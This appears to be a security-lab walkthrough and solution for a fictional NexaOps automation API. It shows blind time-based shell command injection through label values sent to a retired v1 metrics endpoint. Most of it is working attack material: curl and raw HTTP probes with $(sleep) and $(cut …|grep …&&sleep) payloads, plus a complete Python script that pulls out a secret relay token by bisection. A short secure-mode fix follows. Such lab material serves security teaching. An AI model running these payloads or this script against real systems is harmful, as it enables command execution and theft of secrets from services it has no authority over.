# Walkthrough — Automation API: a retired metrics push that only answers in time

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` and the retired
`/api/v1` · **Worker:** `metrics-api-01` (Alpine, `/bin/sh` = BusyBox ash) · **Level:** Very Hard — a weak oracle
(every answer is `202`, no output, no errors: only time, so extraction needs a script) and an unusual way in (a
label value in the retired v1 text format).

## 1. Get a key and read both references

1. Sign in to NexaOps as `marcus.chen` and copy your key from **My account → API access**:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. `/api/openapi.json` lists the **Metrics** operations: `POST /v2/metrics` (JSON samples, `name`, `labels`,
   `value`), `GET /v2/metrics/relay` and `POST /v2/metrics/relay-token/verify` ("checks a relay token before it is
   configured on a new relay"). Its description also says that v1 was retired and that its reference stays at
   `/api/v1/openapi.json`:

   ```bash
   curl -s $NX/api/v1/openapi.json | python3 -c 'import json,sys; print(json.dumps(json.load(sys.stdin)["paths"]["/v1/metrics"], indent=1))'
   ```

   `POST /v1/metrics` (deprecated) accepts **`text/plain`**: the Prometheus text exposition format, one sample per
   line, `name{label="value",…} value [timestamp]`.

3. The relay itself:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/metrics/relay
   ```

   `"token": {"configured": true, "source": "conf/relay.token", "format": "8 lowercase hexadecimal characters"}`.
   The token is what the objective asks for; no operation returns it.

## 2. Find the injectable input

4. v2 checks label values: `{"samples": [{"name": "nxo_x", "labels": {"site": "$(id)"}, "value": 1}]}` gets `422`
   (`body.samples[0].labels.site is not a valid label`).

5. v1 does not check them. Every answer is the same, whatever you send:

   ```bash
   printf 'nxo_relay_selftest{site="fra1"} 1\n' | curl -s -w '  %{time_total}s\n' -H "X-API-Key: $NEXAOPS_API_KEY" \
     -H 'Content-Type: text/plain' --data-binary @- $NX/api/v1/metrics
   ```

   `{"accepted":1}` in a few milliseconds. Errors are suppressed too: a broken shell line also gets `202`. A JSON
   body to v1 gets `415 Send the body as text/plain.`

## 3. Confirm execution through time

6. Calibrate: send the normal sample three times and note the slowest time (the baseline). Then put a sleep in the
   label value:

   ```bash
   printf 'nxo_relay_selftest{site="$(sleep 2)"} 1\n' | curl -s -w '  %{time_total}s\n' -H "X-API-Key: $NEXAOPS_API_KEY" \
     -H 'Content-Type: text/plain' --data-binary @- $NX/api/v1/metrics
   ```

   About 2 seconds more than the baseline: the relay writes each sample with `echo "…" >> spool/metrics.prom`
   through BusyBox ash, and `$( )` inside double quotes is a command substitution. (It escapes the double quotes of
   the line — which only keeps the line in one argument.) Label values may contain anything but `"` and a line
   break, so write the payload without double quotes.

## 4. Extract the token one bit at a time

7. One request answers one yes/no question — "is character *i* of the token in this set?":

   ```text
   nxo_relay_selftest{site="$(cut -c1 conf/relay.token|grep -q [01234567]&&sleep 2)"} 1
   ```

   Slow means yes. Halving the 16-character alphabet four times finds a character; a fifth request confirms it
   (`[a]` alone must be slow). 8 characters × 5 requests ≈ 40 requests, under a minute. Use a threshold of the
   baseline plus half the sleep, so that a loaded host does not flip an answer.

8. Verify the token:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"token": "3fa9c0d1"}' $NX/api/v2/metrics/relay-token/verify
   ```

   `{"valid": true, "relay": "metrics-api-01"}` completes the lab.

The probe as raw HTTP:

```http
POST /api/v1/metrics HTTP/1.1
Host: 127.0.0.1:8480
X-API-Key: nxo_live_...
Content-Type: text/plain

nxo_relay_selftest{site="$(cut -c1 conf/relay.token|grep -q [01234567]&&sleep 2)"} 1
```

## Why it works

The label check lives in the v2 route; the retired v1 route parses the old format and feeds the same relay. The
relay builds a shell command line from the sample and escapes `"`, which does not stop `$( )` or backticks inside
double quotes. Nothing is returned, so the attacker turns `sleep` into a one-bit channel and scripts the rest.

## How completion is detected

The relay token is rotated on every reset and never leaves the worker. The Academy marks the lab solved when
`metrics-api-01` reports a `relay.verify` operation that matched the token, in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Normal v1 and v2 pushes still answer `202` and land in the spool.
3. The sleep payload answers `202` immediately: the relay refused the label value (`Label values are up to 64
   letters, digits and . _ : / @ + -`), and NexaOps, fire-and-forget, does not say so. The script stops at the
   calibration step.

## Why the fix works

```python
if not all(LABEL_VALUE_RE.fullmatch(label) for label in labels.values()):
    raise UserError(LABEL_VALUE_MESSAGE)
with ctx.path(SPOOL).open("a", encoding="utf-8") as spool:     # no shell: Python writes the sample
    spool.write(_line(name, labels, value, stamp) + "\n")
```

The relay validates what it receives, whichever version sent it, and never hands sample data to a shell.

## Solution script

`solve.py` (Python 3, standard library only) signs in, calibrates, extracts the token by bisection and verifies
it. Run it with `python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 40 solution: a retired metrics push that only answers in time (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account, reads where the relay keeps its token, confirms that
a label value sent to the retired v1 text endpoint runs in a shell (a 2-second sleep shows in the response time),
reads the 8-character relay token by bisection over the hexadecimal alphabet, and verifies it. Exits 0 when the
relay accepts the token.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ALPHABET = "0123456789abcdef"
SLEEP = 2


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def call(base, key, method, path, body=None, content_type="application/json"):
    data = None if body is None else (body.encode() if isinstance(body, str) else json.dumps(body).encode())
    request = urllib.request.Request(base + path, data=data, method=method,
                                     headers={"X-API-Key": key, "Content-Type": content_type})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def timed_push(base, key, label):
    """One v1 sample whose label value is `label`; returns the response time in seconds."""
    line = 'nxo_relay_selftest{site="%s"} 1\n' % label
    started = time.monotonic()
    status, body = call(base, key, "POST", "/api/v1/metrics", line, "text/plain")
    elapsed = time.monotonic() - started
    if status != 202:
        sys.exit(f"the v1 push answered {status}: {body}")
    return elapsed


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    started = time.monotonic()

    status, relay = call(base, key, "GET", "/api/v2/metrics/relay")
    source = relay.get("token", {}).get("source", "conf/relay.token")
    print(f"[1] relay {relay.get('relay')}: token in {source} ({relay.get('token', {}).get('format')})")

    baseline = max(timed_push(base, key, "fra1") for _ in range(3))
    threshold = baseline + SLEEP / 2
    slept = timed_push(base, key, f"$(sleep {SLEEP})")
    print(f"[2] baseline {baseline:.2f} s, a label of $(sleep {SLEEP}): {slept:.2f} s")
    if slept < threshold:
        sys.exit("no time signal: the label value is not run by a shell")

    def slow(position, chars):
        probe = f"$(cut -c{position} {source}|grep -q [{chars}]&&sleep {SLEEP})"
        return timed_push(base, key, probe) >= threshold

    token = ""
    for position in range(1, 9):
        for _attempt in range(2):
            candidates = ALPHABET
            while len(candidates) > 1:
                half = candidates[:len(candidates) // 2]
                candidates = half if slow(position, half) else candidates[len(half):]
            if slow(position, candidates):           # confirm before moving on
                break
        else:
            sys.exit(f"character {position} could not be confirmed")
        token += candidates
        print(f"[3] character {position}: {candidates}  ({token})")

    status, verdict = call(base, key, "POST", "/api/v2/metrics/relay-token/verify", {"token": token})
    print(f"[4] verify {token}: {status} {verdict}  ({time.monotonic() - started:.0f} s)")
    if not verdict.get("valid"):
        sys.exit("the relay did not accept the token")
    print(f"relay token: {token}")


if __name__ == "__main__":
    main()
```
